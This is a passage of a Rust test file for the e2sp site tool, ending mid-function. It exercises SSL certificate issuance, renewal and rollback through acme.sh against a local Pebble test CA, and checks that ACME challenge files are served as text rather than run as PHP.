        let (code, out) = pebble_e2sp(cleanup, args, &[]);
        assert_eq!(code, Some(0), "e2sp {args:?}:\n{out}");
        out
    }

    /// `spawn --ssl --no-wp` of `cleanup`'s site with the CA fault `fault`.
    fn pebble_faulty_spawn(cleanup: &mut SslCleanup, fault: AcmeFault) -> (Option<i32>, String) {
        let home = fault.curl_home();
        let args = ["spawn", cleanup.site.0, "--ssl", "--no-wp"];
        let env = [("CURL_HOME", home.path().to_str().unwrap())];
        pebble_e2sp(cleanup, &args, &env)
    }

    /// Runs the installed acme.sh; returns (exit code, stdout + stderr).
    fn real_acme(args: &[&str]) -> (Option<i32>, String) {
        let out = std::process::Command::new(INSTALLED_ACME)
            .args(args)
            .output()
            .unwrap();
        let text = format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        (out.status.code(), text)
    }

    /// `serial=…` of the first certificate in `pem`, if there is one.
    fn serial_of(pem: &[u8]) -> Option<String> {
        use std::io::Write;
        let mut child = std::process::Command::new("openssl")
            .args(["x509", "-noout", "-serial"])
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::null())
            .spawn()
            .unwrap();
        // openssl may stop reading after the first certificate.
        let _ = child.stdin.take().unwrap().write_all(pem);
        let out = child.wait_with_output().unwrap();
        out.status
            .success()
            .then(|| String::from_utf8_lossy(&out.stdout).trim().to_string())
    }

    /// Serial of the site's installed certificate.
    fn installed_serial(site: &SslTestSite) -> String {
        serial_of(&std::fs::read(format!("{}/fullchain.pem", site.ssl_root())).unwrap()).unwrap()
    }

    /// Waits until nginx serves the certificate with this `serial` for the
    /// site (a reload is asynchronous).
    fn assert_serves_serial(site: &SslTestSite, serial: &str) {
        retry_until(&format!("{} never served {serial}", site.0), || {
            let out = std::process::Command::new("openssl")
                .args(["s_client", "-connect", "127.0.0.1:443"])
                .args(["-servername", site.0])
                .stdin(std::process::Stdio::null())
                .output()
                .unwrap();
            match serial_of(&out.stdout) {
                Some(served) if served == serial => Ok(()),
                other => Err(format!("{other:?}: {out:?}")),
            }
        });
    }

    /// Asserts the installed chain leads to Pebble's root and names the site.
    fn assert_issued_by_pebble(site: &SslTestSite) {
        let chain = format!("{}/fullchain.pem", site.ssl_root());
        let out = std::process::Command::new("openssl")
            .args(["verify", "-CAfile", PEBBLE_ROOT, "-untrusted", &chain])
            .args(["-verify_hostname", site.0, &chain])
            .output()
            .unwrap();
        assert!(out.status.success(), "{out:?}");
    }

    /// No test of this image can reach a real CA: every CA host acme.sh knows
    /// is loopback, and without root's `.curlrc` nothing answers for Let's
    /// Encrypt with a trusted certificate (a site on 443 does not have one).
    #[test]
    #[ignore]
    fn test_pebble_no_real_ca_is_reachable_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_no_real_ca_is_reachable_as_root") {
            return;
        }
        let script = std::fs::read_to_string(INSTALLED_ACME).unwrap();
        let hosts: std::collections::BTreeSet<&str> = script
            .lines()
            .filter(|l| l.starts_with("CA_") || l.starts_with("_ZERO_EAB_ENDPOINT"))
            .filter_map(|l| l.split_once("=\"https://"))
            .filter_map(|(_, rest)| rest.split(['/', '"']).next())
            .collect();
        assert!(hosts.contains(LETS_ENCRYPT_HOST), "{hosts:?}");
        assert!(hosts.contains("acme.zerossl.com"), "{hosts:?}");
        for host in hosts {
            let addrs = addresses_of(host);
            assert!(only_loopback(&addrs), "{host}: {addrs:?}");
        }

        let mut cleanup = x67_guard("pebble-closed.e2sp.test");
        let site = cleanup.site.0;
        pebble_ok(&mut cleanup, &["spawn", site, "--ssl", "--no-wp"]);
        let unrouted = std::process::Command::new("curl")
            .args(["-q", "-sS", "--max-time", "5"])
            .arg(format!("https://{LETS_ENCRYPT_HOST}/directory"))
            .output()
            .unwrap();
        assert!(!unrouted.status.success(), "{unrouted:?}");
        assert!(unrouted.stdout.is_empty(), "{unrouted:?}");
    }

    /// A certificate from the CA is installed, served and renewable: the
    /// renewal command e2sp tells users replaces the served certificate
    /// through the reload command e2sp registered, and `update --ssl` stays a
    /// no-op. The HTTP-01 token is gone after each issuance.
    #[test]
    #[ignore]
    fn test_pebble_issue_and_renew_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_issue_and_renew_as_root") {
            return;
        }
        let mut cleanup = x67_guard("pebble-renew.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        pebble_ok(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"]);
        assert_renewable_registration(&site, CHALLENGE_ROOT);
        assert_issued_by_pebble(&site);
        let first = installed_serial(&site);
        assert_serves_serial(&site, &first);
        assert!(!std::path::Path::new(&format!("{}/.well-known", site.root())).exists());

        // Not due: skipped (exit 2) without --force, as e2sp's hint implies.
        let (code, out) = real_acme(&["--renew", "-d", site.0]);
        assert_eq!(code, Some(2), "{out}");
        assert_eq!(installed_serial(&site), first);

        let (code, out) = real_acme(&["--renew", "-d", site.0, "--force"]);
        assert_eq!(code, Some(0), "{out}");
        let second = installed_serial(&site);
        assert_ne!(second, first);
        assert_serves_serial(&site, &second);
        assert_issued_by_pebble(&site);
        assert_renewable_registration(&site, CHALLENGE_ROOT);
        assert!(!std::path::Path::new(&format!("{}/.well-known", site.root())).exists());
        assert_ssl_no_op(&site);
        assert_eq!(installed_serial(&site), second);
    }

    /// After `delete`, a re-spawn restores the removed registration and reuses
    /// the certificate (no order at the CA). If that registration names another
    /// webroot, it re-issues with `--force` over the existing key.
    #[test]
    #[ignore]
    fn test_pebble_respawn_reuses_or_reissues_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_respawn_reuses_or_reissues_as_root") {
            return;
        }
        let mut cleanup = x67_guard("pebble-respawn.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let spawn = ["spawn", site.0, "--ssl", "--no-wp"];
        let removed = format!("{}.removed", site.acme_conf());
        pebble_ok(&mut cleanup, &spawn);
        let first = installed_serial(&site);
        pebble_ok(&mut cleanup, &["delete", site.0]);
        cleanup.delete_site = false;
        assert!(std::path::Path::new(&removed).is_file());

        let requests = std::fs::read(PEBBLE_REQUESTS).unwrap();
        let out = pebble_ok(&mut cleanup, &spawn);
        assert!(out.contains("restored its acme.sh registration"), "{out}");
        assert_eq!(std::fs::read(PEBBLE_REQUESTS).unwrap(), requests);
        assert_eq!(installed_serial(&site), first);
        assert_renewable_registration(&site, CHALLENGE_ROOT);
        assert!(!std::path::Path::new(&removed).exists());

        pebble_ok(&mut cleanup, &["delete", site.0]);
        cleanup.delete_site = false;
        let conf = std::fs::read_to_string(&removed).unwrap();
        let foreign = conf.replace(CHALLENGE_ROOT, "/srv/elsewhere");
        assert_ne!(conf, foreign);
        std::fs::write(&removed, foreign).unwrap();
        let out = pebble_ok(&mut cleanup, &spawn);
        assert!(out.contains("re-issuing"), "{out}");
        assert_ne!(installed_serial(&site), first);
        assert_renewable_registration(&site, CHALLENGE_ROOT);
    }

    /// The CA cannot validate the domain (its DNS fails): the spawn names the
    /// cause with the DNS checklist, is reverted and unregistered; once the DNS
    /// works, the same command succeeds despite the key acme.sh kept.
    #[test]
    #[ignore]
    fn test_pebble_refused_validation_reverts_spawn_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_refused_validation_reverts_spawn_as_root") {
            return;
        }
        let mut cleanup = x67_guard("pebble-refused.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let spawn = ["spawn", site.0, "--ssl", "--no-wp"];
        let dns = BrokenDns::new(site.0);
        let (code, out) = pebble_e2sp(&mut cleanup, &spawn, &[]);
        assert_eq!(code, Some(1), "{out}");
        let expected = format!("Domain verification failed for '{}'", site.0);
        assert!(out.contains(&expected), "{out}");
        assert!(out.contains("DNS has propagated"), "{out}");
        assert_rolled_back(&site);

        drop(dns);
        let out = pebble_ok(&mut cleanup, &spawn);
        assert!(out.contains("re-issuing"), "{out}");
        assert_renewable_registration(&site, CHALLENGE_ROOT);
        assert_serves_serial(&site, &installed_serial(&site));
    }

    /// A refused validation during `update --ssl` leaves the site as it was
    /// (config, no token, no SSL dir) and unregisters the domain; a
    /// registration that existed before is kept and named.
    #[test]
    #[ignore]
    fn test_pebble_refused_validation_reverts_update_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_refused_validation_reverts_update_as_root") {
            return;
        }
        let mut cleanup = x67_guard("pebble-update.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        spawn_static_http_site(&site, &mut cleanup);
        let before = std::fs::read_to_string(site.conf()).unwrap();
        let dns = BrokenDns::new(site.0);
        let mut refused = || {
            let (code, out) = pebble_e2sp(&mut cleanup, &["update", site.0, "--ssl"], &[]);
            assert_eq!(code, Some(1), "{out}");
            assert!(out.contains("Domain verification failed"), "{out}");
            assert_eq!(std::fs::read_to_string(site.conf()).unwrap(), before);
            assert!(!std::path::Path::new(&site.ssl_root()).exists());
            assert!(!std::path::Path::new(&format!("{}/.well-known", site.root())).exists());
            out
        };

        let out = refused();
        assert!(!out.contains("acme.sh still tracks"), "{out}");
        assert!(!std::path::Path::new(&site.acme_conf()).exists());
        assert!(std::path::Path::new(&format!("{}.removed", site.acme_conf())).is_file());

        // Registered outside e2sp, by an issuance that fails the same way.
        let root = site.root();
        let issue = ["--issue", "-d", site.0, "--webroot", &root, "--force"];
        let (code, out) = real_acme(&[&issue[..], &["--server", "letsencrypt"]].concat());
        assert_eq!(code, Some(1), "{out}");
        assert!(std::path::Path::new(&site.acme_conf()).is_file(), "{out}");
        let out = refused();
        assert!(out.contains("acme.sh still tracks"), "{out}");
        assert!(std::path::Path::new(&site.acme_conf()).is_file());

        drop(dns);
        pebble_ok(&mut cleanup, &["update", site.0, "--ssl"]);
        assert_renewable_registration(&site, CHALLENGE_ROOT);
    }

    /// The certificate is issued but its reload command fails: the spawn is
    /// reverted and unregistered, and a re-run reuses that certificate.
    #[test]
    #[ignore]
    fn test_pebble_failed_reload_reverts_spawn_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_failed_reload_reverts_spawn_as_root") {
            return;
        }
        let mut cleanup = x67_guard("pebble-reload.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let spawn = ["spawn", site.0, "--ssl", "--no-wp"];
        // Only the reload command runs systemctl (e2sp reloads nginx itself).
        let (_shims, path) = urls_path_shim("systemctl", "exit 1");
        let (code, out) = pebble_e2sp(&mut cleanup, &spawn, &[("PATH", &path)]);
        assert_eq!(code, Some(1), "{out}");
        assert!(out.contains("Failed to install SSL certificate"), "{out}");
        assert!(out.contains("Reload error"), "{out}");
        assert_rolled_back(&site);

        let out = pebble_ok(&mut cleanup, &spawn);
        assert!(out.contains("restored its acme.sh registration"), "{out}");
        assert_renewable_registration(&site, CHALLENGE_ROOT);
    }

    /// Let's Encrypt's rate-limit answer reaches the user with its reason and
    /// retry time, and the spawn is reverted and unregistered.
    #[test]
    #[ignore]
    fn test_pebble_rate_limit_reverts_spawn_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_rate_limit_reverts_spawn_as_root") {
            return;
        }
        let mut cleanup = x67_guard("pebble-limit.e2sp.test");
        let (code, out) = pebble_faulty_spawn(&mut cleanup, AcmeFault::RateLimited);
        assert_eq!(code, Some(1), "{out}");
        assert!(out.contains("Failed to issue SSL certificate"), "{out}");
        // e2sp wraps quoted output at 80 columns: compare without the breaks.
        let flat = out.replace("\n    | ", " ");
        assert!(flat.contains("too many certificates (5)"), "{out}");
        assert!(flat.contains("retry after 2030-01-01"), "{out}");
        assert!(!out.contains("Domain verification failed"), "{out}");
        assert_rolled_back(&cleanup.site);
    }

    /// One `badNonce` is retried by acme.sh, so the spawn succeeds; a CA that
    /// answers nothing else ends the issuance (after 20 tries, ~23 s), and the
    /// spawn is reverted and unregistered.
    #[test]
    #[ignore]
    fn test_pebble_bad_nonce_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_bad_nonce_as_root") {
            return;
        }
        let refused = |port: AcmeFault| {
            let log = std::fs::read_to_string(PEBBLE_REQUESTS).unwrap();
            log.lines()
                .filter(|l| l.starts_with(&format!("{} ", port as u16)) && l.ends_with(" 400"))
                .count()
        };
        // The log also holds the requests of earlier runs in this container.
        let before = refused(AcmeFault::OneBadNonce);
        let mut cleanup = x67_guard("pebble-nonce.e2sp.test");
        let (code, out) = pebble_faulty_spawn(&mut cleanup, AcmeFault::OneBadNonce);
        assert_eq!(code, Some(0), "{out}");
        assert_eq!(refused(AcmeFault::OneBadNonce) - before, 1);
        assert_renewable_registration(&cleanup.site, CHALLENGE_ROOT);

        let before = refused(AcmeFault::OnlyBadNonces);
        let mut cleanup = x67_guard("pebble-nonces.e2sp.test");
        let (code, out) = pebble_faulty_spawn(&mut cleanup, AcmeFault::OnlyBadNonces);
        assert_eq!(code, Some(1), "{out}");
        assert!(out.contains("Failed to issue SSL certificate"), "{out}");
        assert!(out.contains("Giving up sending to CA server"), "{out}");
        assert_eq!(refused(AcmeFault::OnlyBadNonces) - before, 20);
        assert_rolled_back(&cleanup.site);
    }

    /// Runs `e2sp <args>` with a CA that never answers the challenge request, and
    /// interrupts it (Ctrl-C) then. Asserts that acme.sh and its `curl` die with it
    /// and that exactly one token stays in `webroot`; returns its name.
    fn interrupt_stalled_issue(args: &[&str], webroot: &str) -> Vec<String> {
        let ca = StalledCa::start();
        let mut e2sp = RunningE2sp {
            child: std::process::Command::new(env!("CARGO_BIN_EXE_e2sp"))
                .args(args)
                .env("CURL_HOME", ca.curl_home.path())
                .stdin(std::process::Stdio::null())
                .stdout(std::process::Stdio::null())
                .stderr(std::process::Stdio::null())
                .spawn()
                .unwrap(),
            sleep: None,
        };
        // The challenge request: acme.sh's only one that never ends.
        let stalled_curl = || pid_of_command(&["curl", "/chalZ/"]);
        assert!(
            poll_for(60, || stalled_curl().is_some()),
            "acme.sh never sent the challenge request: e2sp {:?}",
            e2sp.child.try_wait()
        );
        let curl = stalled_curl().unwrap();
        e2sp.sleep = curl.parse().ok();
        let tokens = challenge_tokens(webroot);
        assert_eq!(tokens.len(), 1, "{tokens:?}");

        // SAFETY: plain `kill` of our own child process.
        assert_eq!(
            unsafe { libc::kill(e2sp.child.id() as libc::pid_t, libc::SIGINT) },
            0
        );
        assert!(
            poll_for(10, || e2sp.child.try_wait().unwrap().is_some()),
            "e2sp kept running"
        );
        assert!(poll_for(5, || pid_dead(&curl)), "curl {curl} survived");
        assert_eq!(challenge_tokens(webroot), tokens);
        tokens
    }

    /// Ctrl-C while the CA does not answer the challenge request: acme.sh and
    /// its `curl` die with e2sp. Being killed, acme.sh leaves its HTTP-01 token
    /// in the webroot (no secret: it was about to be public) and the
    /// registration. Once the SSL directory e2sp names is removed (no rollback
    /// on Ctrl-C), `update --ssl` succeeds, but nothing removes that token, not even
    /// `delete`: it is outside the site.
    #[test]
    #[ignore]
    fn test_pebble_interrupted_issue_leaves_token_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_interrupted_issue_leaves_token_as_root") {
            return;
        }
        let _dir = WithoutChallengeDir::new();
        let mut cleanup = x67_guard("pebble-sigint.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        spawn_static_http_site(&site, &mut cleanup);
        let tokens = interrupt_stalled_issue(&["update", site.0, "--ssl"], CHALLENGE_ROOT);
        assert_no_challenges_in(&site);
        assert!(std::path::Path::new(&site.acme_conf()).is_file());

        let (code, out) = pebble_e2sp(&mut cleanup, &["update", site.0, "--ssl"], &[]);
        assert_eq!(code, Some(1), "{out}");
        let advice = format!("sudo rm -r {}", site.ssl_root());
        assert!(out.contains(&advice), "{out}");
        std::fs::remove_dir(site.ssl_root()).unwrap();
        pebble_ok(&mut cleanup, &["update", site.0, "--ssl"]);
        assert_renewable_registration(&site, CHALLENGE_ROOT);
        assert_no_challenges_in(&site);
        pebble_ok(&mut cleanup, &["delete", site.0]);
        cleanup.delete_site = false;
        assert_eq!(site.site_leftovers(), Vec::<String>::new());
        assert_eq!(challenge_tokens(CHALLENGE_ROOT), tokens);
    }

    /// Pid of a live process whose command line contains every one of `parts`.
    fn pid_of_command(parts: &[&str]) -> Option<String> {
        std::fs::read_dir("/proc")
            .unwrap()
            .filter_map(|entry| entry.ok()?.file_name().into_string().ok())
            .filter(|name| name.bytes().all(|b| b.is_ascii_digit()))
            .find(|pid| {
                let raw = std::fs::read(format!("/proc/{pid}/cmdline")).unwrap_or_default();
                let line = String::from_utf8_lossy(&raw);
                parts.iter().all(|part| line.contains(part))
            })
    }

    /// Names of the functions in `source` that call one of the gates of the
    /// Pebble leg, however they use the result (a helper wrapping a gate is
    /// reported by its own name). Comments and the gates themselves are skipped.
    fn pebble_gated_tests(source: &str) -> std::collections::BTreeSet<String> {
        // Matches both gates; split so that this line does not match itself.
        let call = concat!("pebble_acme_or_", "skip(");
        let mut current = "";
        let mut names = std::collections::BTreeSet::new();
        for line in source.lines().map(str::trim) {
            if let Some(name) = fn_signature_name(line) {
                current = name;
            } else if line.contains(call)
                && !line.starts_with("//")
                && !current.ends_with(call.trim_end_matches('('))
            {
                names.insert(current.to_string());
            }
        }
        names
    }

    /// The Pebble leg runs exactly the tests in docker/common/pebble/tests.txt:
    /// a gated test missing there, in any source file of the crate, would never
    /// run with the real acme.sh.
    #[test]
    fn test_pebble_test_list_matches_the_gates() {
        let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR"));
        let gated: std::collections::BTreeSet<String> = ["src", "tests"]
            .iter()
            .flat_map(|dir| walkdir::WalkDir::new(root.join(dir)))
            .map(|entry| entry.unwrap().into_path())
            .filter(|path| path.extension().is_some_and(|ext| ext == "rs"))
            .flat_map(|path| pebble_gated_tests(&std::fs::read_to_string(path).unwrap()))
            .collect();
        let listed: std::collections::BTreeSet<String> =
            include_str!("../docker/common/pebble/tests.txt")
                .lines()
                .filter(|l| !l.is_empty() && !l.starts_with('#'))
                .map(str::to_string)
                .collect();
        assert_eq!(gated, listed);
    }

    #[test]
    fn test_pebble_gated_tests_finds_both_gates_only() {
        let gate = "acme_or_skip(\"x\")";
        let source = format!(
            "fn a() {{\n  if !pebble_{gate} {{\n}}\nfn b() {{\n  if !fake_{gate} {{\n}}\n\
             fn c() {{\n  if !fake_or_pebble_{gate} {{\n}}\n\
             fn d() {{\n  let run = x && pebble_{gate};\n}}\n\
             fn e() {{\n  // pebble_{gate}\n}}\n\
             fn fake_or_pebble_acme_or_skip(test: &str) {{\n  pebble_{gate}\n}}\n"
        );
        let found: Vec<String> = pebble_gated_tests(&source).into_iter().collect();
        assert_eq!(found, ["a", "c", "d"]);
    }

    // ===== END Pebble =====

    // ===== BEGIN ACME challenge directory (docs/plans/acme-challenge-dir.md) =====
    // Root-only `#[ignore]` tests on dedicated `challenge-*.e2sp.test` names.

    /// The templates of e2sp 0.1.x and early builds of 0.2.0, whose configs exist
    /// on the servers.
    const LEGACY_HTTP: &str = include_str!("support/legacy/http.conf.template");
    const LEGACY_HTTPS: &str = include_str!("support/legacy/https.conf.template");

    /// Printed by [`PRINTS_IF_RUN`] only if PHP runs it.
    const PHP_RAN: &str = "PHP-RAN-THIS";

    /// A PHP file that shows whether it was run or sent as text.
    const PRINTS_IF_RUN: &str = "<?php echo 'PHP-RAN', '-THIS';";

    /// Writes `files` (name, content) into the challenge directory of `webroot`.
    fn write_challenges(webroot: &str, files: &[(&str, &str)]) {
        let dir = format!("{webroot}/.well-known/acme-challenge");
        std::fs::create_dir_all(&dir).unwrap();
        for (name, content) in files {
            std::fs::write(format!("{dir}/{name}"), content).unwrap();
        }
    }

    /// What a client gets for a URL, redirects followed.
    #[derive(Debug, PartialEq)]
    struct Answer {
        status: String,
        content_type: String,
        /// `http` or `https`: what the last request used.
        scheme: String,
        body: String,
    }

    /// Fetches `<scheme>://<site>/<path>` from the local nginx, any certificate
    /// accepted.
    fn fetch(site: &SslTestSite, scheme: &str, path: &str) -> Answer {
        let out = std::process::Command::new("curl")
            .args(["-q", "-sS", "-k", "-L", "--max-redirs", "3"])
            .args(["--max-time", "5"])
            .args(["--resolve", &format!("{}:80:127.0.0.1", site.0)])
            .args(["--resolve", &format!("{}:443:127.0.0.1", site.0)])
            .args(["-w", "\n%{http_code}\n%{scheme}\n%{content_type}"])
            .arg(format!("{scheme}://{}/{path}", site.0))
            .output()
            .unwrap();
        assert!(out.status.success(), "{scheme} {path}: {out:?}");
        let text = String::from_utf8(out.stdout).unwrap();
        let mut fields = text.rsplitn(4, '\n').map(str::to_string);
        let mut next = || fields.next().expect("field");
        let (content_type, scheme, status, body) = (next(), next(), next(), next());
        Answer {
            status,
            content_type,
            scheme: scheme.to_lowercase(),
            body,
        }
    }

    /// Asserts what `site` answers on `scheme` for every kind of file below the
    /// challenge path. `served_by` is the scheme that must answer in the end.
    /// `outside` says whether [`CHALLENGE_ROOT`] is there.
    fn assert_challenges(site: &SslTestSite, scheme: &str, served_by: &str, outside: bool) {
        let get = |file: &str| {
            let answer = fetch(site, scheme, &format!(".well-known/acme-challenge/{file}"));
            assert_eq!(answer.scheme, served_by, "{file}: {answer:?}");
            assert!(!answer.body.contains(PHP_RAN), "{file}: {answer:?}");
            answer
        };
        let mut served = vec![("in-site", "site"), ("in-site.php", PRINTS_IF_RUN)];
        let mut missing = vec!["missing", "missing.php", "missing/", "sub/missing"];
        if outside {
            served.push(("outside", "outside"));
            served.push(("outside.php", PRINTS_IF_RUN));
            served.push(("in-both", "outside"));
        } else {
            missing.push("outside");
            served.push(("in-both", "site"));
        }
        for (file, content) in served {
            let answer = get(file);
            let got = (answer.status.as_str(), answer.content_type.as_str());
            assert_eq!(got, ("200", "text/plain"), "{scheme} {file}: {answer:?}");
            assert_eq!(answer.body, content, "{scheme} {file}");
        }
        for file in missing {
            assert_eq!(get(file).status, "404", "{scheme} {file}");
        }
        // The directory itself has an index.php: sent as text, not run.
        assert_eq!(get("").body, PRINTS_IF_RUN);
    }

    /// Inserts a redirect of everything to HTTPS into the port 80 block, as
    /// admins do by hand; from then on nginx answers with nothing else.
    fn redirect_http_to_https(site: &SslTestSite) {
        let config = std::fs::read_to_string(site.conf()).unwrap();
        let redirect = "listen 80;\n   return 301 https://$host$request_uri;\n";
        let edited = config.replacen("listen 80;\n", redirect, 1);
        assert_ne!(edited, config);
        reload_completely(|| {
            std::fs::write(site.conf(), edited).unwrap();
            reload_nginx_checked();
        });
        assert_eq!(http_get(site.0, "/").0, 301);
    }

    /// Both server blocks of a new site look for tokens in the directory outside
    /// the sites, then in the site: as text, never run by PHP, and 404 instead of
    /// the site's front controller. Also if that directory does not exist, and if
    /// port 80 only redirects.
    #[test]
    #[ignore]
    fn test_challenge_locations_serve_tokens_as_root() {
        let _root = root_test_lock();
        let name = "test_challenge_locations_serve_tokens_as_root";
        if !fake_acme_or_skip(name)
            || !e2e_image_or_skip(name, &format!("replaces {CHALLENGE_PARENT}"))
        {
            return;
        }
        let _dir = WithoutChallengeDir::new();
        let mut cleanup = x67_guard("challenge-serve.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        x67_ok(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"]);
        reload_completely(reload_nginx_checked);
        std::fs::write(format!("{}/index.php", site.root()), PRINTS_IF_RUN).unwrap();
        for scheme in ["http", "https"] {
            // The front controller runs, so the checks below would see it.
            assert_eq!(fetch(&site, scheme, "missing").body, PHP_RAN);
        }
        let in_site = [
            ("in-site", "site"),
            ("in-site.php", PRINTS_IF_RUN),
            ("in-both", "site"),
            ("index.php", PRINTS_IF_RUN),
        ];
        write_challenges(&site.root(), &in_site);

        for outside in [false, true] {
            if outside {
                let files = [
                    ("outside", "outside"),
                    ("outside.php", PRINTS_IF_RUN),
                    ("in-both", "outside"),
                ];
                write_challenges(CHALLENGE_ROOT, &files);
            }
            assert_challenges(&site, "http", "http", outside);
            assert_challenges(&site, "https", "https", outside);
        }

        redirect_http_to_https(&site);
        assert_challenges(&site, "http", "https", true);
        remove_test_path(CHALLENGE_PARENT);
        assert_challenges(&site, "http", "https", false);
    }

    /// A legacy template filled in for `site`, with the PHP-FPM socket of `php`.
    fn legacy_config(template: &str, site: &SslTestSite, php: &str) -> String {
        template
            .replace("!{{site_name}}!", site.0)
            .replace("!{{site_path}}!", &site.root())
            .replace("!{{ssl_path}}!", &site.ssl_root())
            .replace(
                "!{{php_fpm_socket}}!",
                &format!("/var/run/php/php{php}-fpm.sock"),
            )
    }

    /// The commands keep working on a config of an earlier e2sp. Only `update --ssl`
    /// of a site without HTTPS changes its old challenge location.
    #[test]
    #[ignore]
    fn test_challenge_legacy_site_keeps_working_as_root() {
        let _root = root_test_lock();
        if !fake_or_pebble_acme_or_skip("test_challenge_legacy_site_keeps_working_as_root") {
            return;
        }
        let mut cleanup = x67_guard("challenge-legacy.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        spawn_static_http_site(&site, &mut cleanup);
        let config = || std::fs::read_to_string(site.conf()).unwrap();
        let http = |php| legacy_config(LEGACY_HTTP, &site, php);
        let load = |config: String| {
            reload_completely(|| {
                std::fs::write(site.conf(), config).unwrap();
                reload_nginx_checked();
            });
        };
        let new_http = config().replace("php8.5", "php8.1");
        load(http("8.1"));

        e2sp_ok(&["update", site.0, "--ssl"]);
        assert_renewable_registration(&site, CHALLENGE_ROOT);
        https_get(&site, 200);
        let (before, https) = {
            let config = config();
            let start = config.find(HTTPS_CONFIG_MARKER).unwrap();
            (config[..start].to_string(), config[start..].to_string())
        };
        assert_eq!(before, format!("{new_http}\n"));
        assert!(https.contains(CHALLENGE_ROOT), "{https}");

        let both = |php| {
            let https = legacy_config(LEGACY_HTTPS, &site, php);
            format!("{}\n{https}", http(php))
        };
        load(both("8.1"));
        assert_ssl_no_op(&site);
        assert_eq!(config(), both("8.1"));
        e2sp_ok(&["update", site.0, "--php", "8.3"]);
        assert_eq!(config(), both("8.3"));
        e2sp_ok(&["deactivate", site.0]);
        e2sp_ok(&["activate", site.0]);
        assert_eq!(config(), both("8.3"));
        https_get(&site, 200);
        e2sp_ok(&["delete", site.0]);
        cleanup.delete_site = false;
        assert_eq!(site.site_leftovers(), Vec::<String>::new());
    }

    /// Asserts that `site`, registered with `webroot`, gets and serves a new
    /// certificate, and that no token is left in the site.
    fn assert_renews_with(site: &SslTestSite, webroot: &str) {
        set_webroot(&site.acme_conf(), webroot);
        assert_renews(site, webroot);
    }

    /// Asserts that `site`, registered with `webroot` already, gets and serves a
    /// new certificate, and that no token is left in the site.
    fn assert_renews(site: &SslTestSite, webroot: &str) {
        let serial = installed_serial(site);

        let (code, out) = real_acme(&["--renew", "-d", site.0, "--force"]);

        assert_eq!(code, Some(0), "{webroot}: {out}");
        assert_ne!(installed_serial(site), serial, "{webroot}: {out}");
        assert_serves_serial(site, &installed_serial(site));
        let conf = std::fs::read_to_string(site.acme_conf()).unwrap();
        assert!(conf.contains(&webroot_line(webroot)), "{conf}");
        assert_eq!(challenge_tokens(&site.root()), Vec::<String>::new());
    }

    /// The real acme.sh renews with the site directory as webroot (served by the
    /// fallback), whether the directory outside the sites exists or not, and with
    /// that directory as webroot; each also if port 80 only redirects, so that
    /// the HTTPS block answers the CA.
    #[test]
    #[ignore]
    fn test_pebble_challenge_locations_renew_as_root() {
        let _root = root_test_lock();
        if !pebble_acme_or_skip("test_pebble_challenge_locations_renew_as_root") {
            return;
        }
        let _dir = WithoutChallengeDir::new();
        let mut cleanup = x67_guard("challenge-renew.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        pebble_ok(&mut cleanup, &["spawn", site.0, "--ssl", "--no-wp"]);
        assert_renews_with(&site, &site.root());

        write_challenges(CHALLENGE_ROOT, &[]);
        assert_renews_with(&site, &site.root());
        assert_renews_with(&site, CHALLENGE_ROOT);

        redirect_http_to_https(&site);
        assert_renews_with(&site, &site.root());
        assert_renews_with(&site, CHALLENGE_ROOT);
        assert_eq!(challenge_tokens(CHALLENGE_ROOT), Vec::<String>::new());
    }

    /// Asserts that nothing for challenges is in the site directory.
    fn assert_no_challenges_in(site: &SslTestSite) {
        let path = format!("{}/.well-known", site.root());
        assert!(!std::path::Path::new(&path).exists(), "{path}");
    }

    /// Leaves of `site` only its certificate and an acme.sh registration with
    /// `webroot`: removed, as `delete` does it, or still `active`.
    fn leave_registration(
        site: &SslTestSite,
        cleanup: &mut SslCleanup,
        webroot: &str,
        active: bool,
    ) {
        e2sp_ok(&["delete", site.0]);
        cleanup.delete_site = false;
        let removed = format!("{}.removed", site.acme_conf());
        set_webroot(&removed, webroot);
        if active {
            std::fs::rename(&removed, site.acme_conf()).unwrap();
        }
    }

    /// The certificate of a site from before the move is reused, whether its
    /// registration was removed or not, and from then on renewed without the site
    /// directory. The CA is not asked: Let's Encrypt allows five identical
    /// certificates a week.
    #[test]
    #[ignore]
    fn test_challenge_respawn_moves_old_registration_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_challenge_respawn_moves_old_registration_as_root") {
            return;
        }
        let mut cleanup = x67_guard("challenge-respawn.e2sp.test");
        let site = SslTestSite(cleanup.site.0);
        let spawn = ["spawn", site.0, "--ssl", "--no-wp"];
        x67_ok(&mut cleanup, &spawn);
        let certificate = installed_serial(&site);
        for (active, how) in [
            (false, "restored its acme.sh registration"),
            (true, "already issued by acme.sh"),
        ] {
            leave_registration(&site, &mut cleanup, &site.root(), active);
            let log = AcmeCallLog::new(&site);
            let stdout = e2sp_ssl_ok(&spawn, &log, &mut cleanup);
            assert!(stdout.contains(how), "{stdout}");
            assert!(
                stdout.contains("not through the site directory"),
                "{stdout}"
            );
            assert!(!log.calls().contains("'--issue'"), "{}", log.calls());
